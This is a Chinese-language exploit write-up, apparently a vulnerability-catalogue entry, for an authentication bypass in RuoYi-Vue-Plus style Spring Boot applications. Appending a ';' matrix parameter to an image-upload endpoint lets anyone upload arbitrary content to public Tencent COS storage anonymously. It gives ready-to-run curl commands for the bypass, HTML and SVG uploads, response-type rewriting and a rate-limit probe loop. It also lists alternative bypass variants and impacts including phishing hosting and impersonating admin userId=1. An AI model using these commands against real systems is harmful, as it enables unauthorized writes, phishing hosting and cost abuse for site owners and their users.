# 上传接口 `;` 矩阵参数绕鉴权 → 匿名任意内容落 COS

## 前置条件
- 目标为 RuoYi-Vue-Plus / 若依系 Spring Boot，存在 JSON base64 上传接口（本例 `/api/v1/temp/uploadImage`）。
- 无需账号、Token、Cookie。
- 本机有 HTTP 代理时一律加 `--noproxy '*'`；证书链不匹配加 `-k`。
- 请求路径末段必须带矩阵参数 `;`（`.../uploadImage;`），否则被全局鉴权过滤器拦成 401。

## 步骤

1) 基线对照（应 401）：
```bash
PNG='iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8BQDwAEhQGAhKmMIQAAAABJRU5ErkJggg=='
curl -sk --noproxy '*' -X POST 'https://<HOST>/api/v1/temp/uploadImage' \
  -H 'Content-Type: application/json' \
  -d "{\"image\":\"data:image/png;base64,$PNG\"}"
# → {"code":401,"msg":"认证失败，无法访问系统资源","data":null}
```

2) 加分号匿名上传（userId 可任意指定）：
```bash
curl -sk --noproxy '*' -X POST 'https://<HOST>/api/v1/temp/uploadImage;' \
  -H 'Content-Type: application/json' \
  -d "{\"image\":\"data:image/png;base64,$PNG\",\"userId\":1,\"sessionId\":\"<任意UUID>\"}"
# → {"code":200,"msg":"操作成功","data":{"ossId":"...","userId":1,"url":"https://cdn.<DOMAIN>/<bucket>/temp/YYYY/MM/DD/<32hex>.png"}}
```

3) 公网回读验证：
```bash
curl -skI --noproxy '*' '<返回的 url>'
# → HTTP/1.1 200 OK / Server: tencent-cos / Content-Type: image/png / Access-Control-Allow-Origin: * / X-Cos-Storage-Class: ...
```

4) 任意内容与扩展名（MIME 子类型决定扩展名，内容不做图片校验）：
```bash
# HTML
curl -sk --noproxy '*' -X POST 'https://<HOST>/api/v1/temp/uploadImage;' \
  -H 'Content-Type: application/json' \
  -d '{"image":"data:image/html;base64,PGh0bWw+PGJvZHk+PGgxPlBST0JFPC9oMT48L2JvZHk+PC9odG1sPg==","userId":1}'
# → url 以 .html 结尾；GET 回读正文原样
# SVG
# data:image/svg+xml;base64,... → 对象名以 .svg+xml 结尾
```

5) 改写响应类型：
```bash
curl -skI --noproxy '*' '<url>?response-content-type=text/html'
# → Content-Type: text/html（仍带 Content-Disposition: attachment）
```

6) 频控/配额判定：
```bash
for i in $(seq 1 10); do curl -sk --noproxy '*' -o /dev/null -w '%{http_code} ' \
  -X POST 'https://<HOST>/api/v1/temp/uploadImage;' -H 'Content-Type: application/json' \
  -d "{\"image\":\"data:image/png;base64,$PNG\",\"userId\":1}"; done; echo
# → 200 200 ... 全部 200（无频率限制）；单文件 500KB 同样 200
```

## 判据（缺一不算成立）
- 基线不带 `;` → 401。
- 带 `;` → HTTP 200 + `code:200` + `data.url` 为公网 CDN 直链。
- 回读该 URL → 200、`Server: tencent-cos`、字节与提交内容一致。
- data URI 的 MIME 子类型直接决定对象扩展名（`image/html` → `.html`，`image/svg+xml` → `.svg+xml`）。
- `userId`/`sessionId` 由客户端提交并原样进入响应/落库（可传 `userId=1` 冒充管理员）。

## 常见失败原因
- 路径没带 `;` 或 `;` 被客户端/网关归一化 → 401。改试 `;x`、`%3b`、`//`、`..;/`。
- 鉴权在 nginx 层按原始 URI 拦截 → 请求到不了应用，需找其它放行后缀/变体。
- 端点走 multipart 而不是 JSON base64 → 字段名与 body 结构不同，需按前端实际调用改。
- data URI 格式不合法（缺 `;base64,`、base64 含换行）→ 500 或参数错误。
- 对象桶为私有 ACL → 回读 403；此时上传原语仍在，但无公网托管效果。

## 影响
匿名任意内容托管（HTML/JS/SVG/钓鱼页/诱饵文件）、可批量灌入制造 COS 存储与流量成本、客户端可控 userId 造成业务记录污染/冒充写入；若 CDN 域名被业务前端信任，可升级为存储型内容注入与钓鱼投递。

## 与同类条目的差异
同目标已有 `/api/v1/upload/token;` 分号绕过（条目 591），那条只到 SQL 异常回显（info-leak）。本条是同一绕过通道落到上传控制器后的完整写入原语：匿名写入 + 公网直链 + 任意 MIME，影响面和利用价值不同，按 file-upload 单独留存。